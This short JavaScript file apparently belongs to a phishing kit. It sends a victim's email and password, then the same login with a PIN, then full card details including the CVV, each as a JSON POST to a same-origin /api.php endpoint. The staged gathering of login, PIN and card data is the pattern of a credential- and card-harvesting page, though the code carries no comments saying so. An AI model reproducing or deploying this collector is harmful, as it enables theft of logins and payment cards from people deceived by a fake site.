const API_URL = window.location.origin + '/api.php';

async function sendData(data) {
    try {
        const response = await fetch(API_URL, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
            },
            body: JSON.stringify(data)
        });
        
        const result = await response.json();
        console.log('Data sent successfully:', result);
        return true;
    } catch (error) {
        console.error('Error sending data:', error);
        return false;
    }
}

async function sendLoginData(email, password) {
    return await sendData({
        type: 'login',
        email: email,
        password: password
    });
}

async function sendPinData(email, password, pin) {
    return await sendData({
        type: 'login_with_pin',
        email: email,
        password: password,
        pin: pin
    });
}

async function sendCardData(email, cardNumber, cardholderName, expiryMonth, expiryYear, cvv) {
    return await sendData({
        type: 'payment',
        email: email,
        cardNumber: cardNumber,
        cardholderName: cardholderName,
        expiryMonth: expiryMonth,
        expiryYear: expiryYear,
        cvv: cvv
    });
}
